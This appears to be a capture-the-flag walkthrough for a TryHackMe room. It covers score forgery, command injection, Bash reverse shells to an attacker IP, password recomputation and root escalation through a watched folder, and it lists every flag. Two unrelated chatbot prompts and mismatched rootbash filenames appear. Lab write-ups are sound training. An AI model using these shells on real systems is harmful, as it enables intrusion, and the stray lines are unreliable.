# SQ1: The Unwinnable Game

The Unwinnable game and the start to Sidequests 2026!

&nbsp;

## Solution :-  

1. Finding 1st Flag : Claim the prize the game always promised.

Start with Nmap:
```text
nmap -sV -A '<TARGET_IP>'
```  

> The scan returns two open ports:  
> 22/tcp open ssh
> 31337/tcp open Elite

Port 31337 is the web portal. '31337' is “leet” in hacker slang, so that was a hint this is the main target. Open `http://<TARGET_IP>:31337/` in a browser.
Right click, 'View Page Source'
> Found,  `/static/sha256.js` & `/static/game.js`  

 Go to ```text http://<TARGET_IP>:31337/static/game.js ```,  
> Found, const SCORE_SECRET = “yeti-loves-round-numbers”;
> And it exposes a submitScore() function.

Under the hood, the function signs the score with HMAC-SHA256 using SCORE_SECRET and sends {score, sig} to /api/score. The server verifies the signature and trusts the result.
Open DevTools (F12), go to the  `Console` tab, and run :
```text submitScore(70)```

The video uses 70 because the endpoint rejects low scores; 70 is comfortably above the threshold. The function signs the score, submits it, and 
> the app redirects to : `http://<TARGET_IP>:31337/vault`  

> Found 1st Flag: `THM{never_trust_a_client_side_scoreboard}`  

We can also use `curl` for sending the commands on website links.

```text
I will send you an email. Analyse whether it is phishing and explain why.
```
> then,  
```text
How does next-token prediction work?
```  

&nbsp;

2. Finding 2nd Flag : Your first foothold on the machine
The vault offers a file-recovery form.
To check if its acting like CMD interface, we check it by 'name of file(what actually we should actually put in input box) ;(followed by semicolon) <some_command>'  
```text creekside_inn; id```  

> The response shows: uid=1001(relay) gid=1001(relay) groups=1001(relay). We have command execution as relay.  

You can run commands one at a time through the form, but a reverse shell is more comfortable. On your attacker box, find your THM VPN address:   
```text ip a```
Look for tun0 (or the VPN interface) IP. Start a listener : 
```text nc -nvlp 12345```  

Now use the GTFOBins Bash reverse shell. Replace `ATTACKER_IP` with your tunnel address:

```text creekside_inn; bash -c 'exec bash -i &>/dev/tcp/ATTACKER_IP/12345 <&1'```  

| Part	| Meaning |
| --- | --- |
| bash -c	| Execute the command inside Bash. |
| exec	| Replace the current process with the new process. |
| bash -i	| Start an interactive Bash shell. |
| &>	| Redirect both standard output and errors. |
| /dev/tcp/ATTACKER_IP/12345	| Open a TCP connection to the attacker's IP on port 12345. |
| <&1	| Redirect standard input from standard output. |  

Submit that as the household value. The listener receives a shell as `relay`. Move to the home directory and read the user flag:  
```text
cd /home/relay
ls
cat user.txt
```
> Flag 2: `THM{the_stream_gives_up_its_files}`.  

&nbsp;

3. Retrieving 3rd Flag : The relay left notes to itself
List the home directory, including hidden files :
```text
ls -la
cat .bash_history
```

The history is a breadcrumb trail:
`
cd /opt
cd cypher-stream
python3 keygen.py
cat flag_enum.txt
cat keygen.py
su operator
`  

Follow it:
```text
cd /opt/cypher-stream
ls -la
cat flag_enum.txt
```

> Found 3rd Flag : ```text THM{the_key_was_hiding_in_the_comments}```.

&nbsp;

4. Retrieve the 4th flag : The same recipe, every time  

Read the key generator:
```text cat keygen.py```

It will look like this:
`
ROTATION_SALT = “ransommit-cypher-2026”
def operator_password() -> str:
hostname = socket.gethostname()
digest = hashlib.sha256((hostname + ROTATION_SALT).encode()).hexdigest()
return digest[:16]
`  
The password is deterministic: hostname plus a static salt, hashed with SHA-256, truncated to 16 hex characters. The generator is right there, so run it:  
```text python3 keygen.py```  

> The output is: ```text 88986b5ea2e6d9c5```

Switch to the operator account : ```text su operator```  

Enter the generated password. Operator’s current directory may not be readable, so move to the home directory first:
```text
cd ~
ls
cat operator.txt
```

> Found 4th Flag : ```text THM{same_recipe_every_time}```.

5. Retrieving 5th Flag : Who really runs the relay

Operator’s `README` explains what comes next: no sudo, but anything that needs root can be dropped in `maintenance/` and it will be picked up within seconds.
It will automatically be runned by root.

**METHOD I - Setting up a listener**  :-  
When we read the README file, it tells us about putting some file in the maintenance directory. Let’s try putting reverse shell file in /maintenance.

```text echo "/bin/bash -i >& /dev/tcp/<YOUR_IP>/1337 0>&1" > sachin_file.sh```  

| Part | Meaning |
| --- | ---|
| echo | Writes the command into a file. |
| /bin/bash -i | Starts an interactive Bash shell. |
| >& /dev/tcp/YOUR_IP/1337 | Sends shell output to your machine through TCP. |
| 0>&1 | Redirects shell input through the same connection. |
| > | Saves the command in sachin_file.sh. |  

Use the IP through which you are connected to TryHackMe (tun0).  
Now start Netcat on port 1337 for a root reverse shell : ```text nc -nvlp 1337```.   

| Part | Meaning |
| --- | ---|
| nc | Netcat. |
| -l | Listen for connections. |
| -v | Verbose output. |
| -n | Don't resolve DNS names. |  

sachin_file.sh runs automatically the reverse shell script(It was told in README file). After this, head over to the terminal where we used nc -nvlp 1337, and you will get a root reverse shell.  
Go to /root and view root.txt for the last flag :
```text
cd /root
cat root.txt
```
> Retrieved 5th Flag : ```text THM{the_yeti_trusted_too_soon}```.

&nbsp;

**METHOD II - Without listener ? Using the same CMD tab** :-  
As operator, I found a maintenance folder being watched by a root process anything dropped there gets executed as root automatically. Dropped a script to make a SUID copy of bash:
```text
echo '#!/bin/bash
cp /bin/bash /tmp/rootbash1
chmod u+s /tmp/rootbash1' >  ~/maintenance/sachin_bash1.sh
```

This file `sachin_bash1.sh` will get executated by root & deleted (it will still keep running but deleted from original position where you created in `/tmp/rootbash1`.  
Verify the SUID binary  ```text ls -l /tmp/rootbash2```  
Your output : `-rwsr-xr-x 1 root root ... /tmp/rootbash2`  
The 's' indicates the SUID bit is enabled, and the file is owned by root.  
Check ```text whoami```  
then, ```text /tmp/rootbash1 -p```  
You get the root access, check ```text whoami```  
Get the flag 
```text 
cd /root
cat root.txt
```

> Got the flag : ```text THM{the_yeti_trusted_too_soon}```.

&nbsp;

## Answers :-
Q.1] Claim the prize the game always promised.  
--> ```text THM{never_trust_a_client_side_scoreboard}```.  

Q.2] Your first foothold on the machine.  
--> ```text THM{the_stream_gives_up_its_files}```.   

Q.3] The relay left notes to itself.  
--> ```text THM{the_key_was_hiding_in_the_comments}```.  

 Q.4] The same recipe, every time.  
--> ```text THM{same_recipe_every_time}```.  

Q.5] Who really runs the relay.  
--> ```text THM{the_yeti_trusted_too_soon}```.  

&nbsp;

---

This Room :- [SQ1: The Unwinnable Game](https://tryhackme.com/room/sq1-the-unwinnable-game-se4d)
